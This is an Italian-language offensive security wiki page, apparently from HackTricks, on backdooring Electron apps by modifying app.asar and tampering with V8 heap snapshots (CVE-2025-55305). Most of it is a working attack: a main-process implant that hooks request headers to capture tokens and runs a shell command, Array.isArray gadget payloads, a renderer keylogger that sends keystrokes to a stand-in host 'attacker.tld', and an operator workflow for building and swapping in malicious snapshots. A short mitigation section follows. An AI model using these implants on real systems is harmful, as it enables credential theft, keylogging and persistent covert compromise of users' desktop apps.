# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Iniezione di codice locale e manomissione degli snapshot in Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Iniezione di codice locale in Electron

Se puoi modificare o strumentare un'applicazione Electron installata localmente, potresti riuscire a farle eseguire JavaScript arbitrario. Vedi:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Per una superficie di debug locale tramite Node Inspector o Chromium DevTools, vedi [Abuso del debug di Node Inspector/CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Post-sfruttamento: impianti ASAR/processo principale

Se ottieni **l'accesso in scrittura** alla directory delle risorse di un'app Electron, una tecnica di post-sfruttamento molto pratica consiste nel **modificare `app.asar`** (o l'entry point JavaScript che carica) e attendere che l'utente riavvii l'app. A differenza di una XSS limitata al renderer, il codice caricato dal **processo principale** viene eseguito nel **runtime Node.js** dell'app, quindi di norma può accedere al **filesystem**, avviare comandi, agganciarsi alle API di Electron, e ispezionare lo stato autenticato dell'applicazione.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Flusso di lavoro tipico:

1. Estrai `app.asar` e individua il file di avvio effettivo in `package.json` (`main`) o nella logica di avvio esistente.
2. Aggiungi un piccolo loader nel **processo principale** (o un hook di preload/processo principale) e ricomprimi l'archivio.
3. Attendi che l'applicazione venga riavviata e usa l'impianto per acquisire dati runtime dopo che l'utente sblocca o autentica l'app desktop.

Esempio minimo di modifica al bootstrap:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Implicazioni pratiche:

- **Furto di dati di client attendibili**: quando l'app desktop decritta o carica i dati dell'utente, l'impianto può leggerli dal runtime. Ecco perché i **client di messaggistica E2EE** (Signal/Slack/Mattermost) e i **gestori di vault/segreti** restano bersagli interessanti a livello endpoint.
- **Abuso di sessioni/token**: gli impianti Electron possono sottrarre cookie dell'app, token bearer, intestazioni delle richieste, file dell'area di lavoro o credenziali dei repository esposti al client in esecuzione (ad esempio, estensioni di VS Code autenticate o integrazioni Git).
- **Pivot nel contesto della vittima**: un'app modificata può inoltrare richieste tramite la workstation della vittima, riutilizzando il suo IP, l'impronta TLS e la sessione dell'applicazione, invece di limitarsi a esfiltrare token grezzi.

> [!NOTE]
> Se il target abilita **l'integrità ASAR** / **OnlyLoadAppFromAsar** o le **fuse** di Electron con protezioni rafforzate, potrebbe essere necessario un diverso metodo locale di caricamento del codice (ad esempio, l'abuso delle fuse o la manomissione degli snapshot). Consulta la pagina sull'iniezione specifica per macOS per ulteriori opzioni di impianto locale e dettagli sulle fuse.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Backdoor locale tramite manomissione degli snapshot heap V8 (Electron/Chromium) – CVE-2025-55305

Le app basate su Electron e Chromium deserializzano all'avvio uno snapshot heap V8 precompilato (`v8_context_snapshot.bin` e, facoltativamente, `browser_v8_context_snapshot.bin`) per inizializzare ogni isolate V8 (processo principale, preload, renderer). Storicamente, le fuse di integrità di Electron non consideravano questi snapshot contenuti eseguibili, perciò sfuggivano sia ai controlli d'integrità basati sulle fuse sia alle verifiche di firma del codice del sistema operativo. Di conseguenza, sostituire lo snapshot in un'installazione scrivibile dall'utente permetteva di eseguire codice in modo furtivo e persistente all'interno dell'app, senza modificare i binari firmati o l'ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Punti chiave

- Lacuna d'integrità: `EnableEmbeddedAsarIntegrityValidation` e `OnlyLoadAppFromAsar` convalidano il JavaScript dell'app all'interno dell'ASAR, ma non coprivano gli snapshot heap V8 (CVE-2025-55305). Anche Chromium non verifica l'integrità degli snapshot.<sup>[[3]](#references)[[4]](#references)</sup>
- Prerequisiti dell’attacco: scrittura di file locali nella directory di installazione dell’app. È una situazione comune nei sistemi in cui le app Electron o i browser Chromium sono installati in percorsi scrivibili dall’utente (ad es., %AppData%\Local su Windows; /Applications, con alcune limitazioni, su macOS).
- Effetto: esecuzione affidabile di JavaScript dell’attaccante in qualsiasi isolate, sovrascrivendo una funzione integrata usata di frequente (un «gadget»), con conseguente possibilità di persistenza e di elusione della verifica della firma del codice.
- Superficie interessata: app Electron (anche con i fuse abilitati) e browser basati su Chromium che caricano snapshot da percorsi scrivibili dall’utente.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Generazione di uno snapshot malevolo senza compilare Chromium

- Usare il pacchetto precompilato `electron-mksnapshot` per compilare un payload JS in uno snapshot e sovrascrivere `v8_context_snapshot.bin` dell’applicazione.<sup>[[5]](#references)[[6]](#references)</sup>

Payload minimo che genera un errore quando viene chiamato `Array.isArray`:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Instradamento del payload consapevole degli isolate (esecuzione di codice diverso nel processo principale e nel renderer)

- Rilevamento del processo principale: globali disponibili solo in Node, come `process.pid`, `process.binding()` o `process.dlopen`, sono presenti nell’isolate del processo principale.
- Rilevamento del browser/renderer: globali disponibili solo nel browser, come `alert`, sono accessibili quando si opera nel contesto di un documento.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Esempio di gadget che verifica una sola volta le funzionalità Node del processo principale

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC di furto di dati dal contesto del renderer/browser (ad es., Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Procedura operativa

1) Scrivere `payload.js` per sovrascrivere una funzione integrata comune (ad es., `Array.isArray`) e, facoltativamente, usare diramazioni in base all’isolate.
2) Compilare lo snapshot senza i sorgenti di Chromium, usando una versione principale di `electron-mksnapshot` corrispondente alla versione principale di Electron di destinazione:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Sovrascrivere i file snapshot dell’applicazione di destinazione in base all’impostazione del fuse:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (usato dai processi non principali e dal processo principale, a meno che non sia abilitato il fuse separate-browser-snapshot)
   - `browser_v8_context_snapshot.bin` (usato dal processo principale quando è abilitato `LoadBrowserProcessSpecificV8Snapshot`)
4) Avviare l’applicazione; il gadget viene eseguito ogni volta che si usa la funzione integrata scelta.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Note e considerazioni

- Elusione dei controlli di integrità e delle firme: i file snapshot non sono considerati eseguibili nativi dai controlli di firma del codice e, storicamente, non erano coperti dai fuse di Electron né dai controlli di integrità di Chromium.
- Persistenza: la sostituzione dello snapshot in un’installazione scrivibile dall’utente in genere persiste dopo il riavvio dell’app e fa apparire l’app firmata e legittima.
- Browser Chromium: lo stesso principio di manomissione si applica a Chrome e ai suoi derivati installati in percorsi scrivibili dall’utente. Chrome dispone di altre misure di mitigazione dell’integrità, ma esclude esplicitamente gli attacchi fisicamente locali dal proprio modello di minaccia.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Rilevamento e mitigazioni

- Trattare gli snapshot come contenuto eseguibile e includerli nei controlli di integrità (correzione CVE-2025-55305).
- Preferisci percorsi di installazione scrivibili solo dagli amministratori; stabilisci una baseline e monitora gli hash di `v8_context_snapshot.bin` e `browser_v8_context_snapshot.bin`.
- Rileva la manomissione delle funzioni integrate nelle prime fasi di runtime e le modifiche inattese agli snapshot; genera un avviso quando gli snapshot deserializzati non corrispondono ai valori previsti.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [JS-Tap v3: post-sfruttamento degli endpoint con impianti JavaScript](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Elusione dei controlli di integrità del codice per installare backdoor locali in Signal, 1Password, Slack e altri](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Fuse di Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Integrità di ASAR in Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Snapshot di avvio personalizzati di V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: disabilitare il caricamento di codice non firmato (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [FAQ sulla sicurezza di Chrome: gli attacchi con accesso fisico locale non rientrano nell'ambito](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
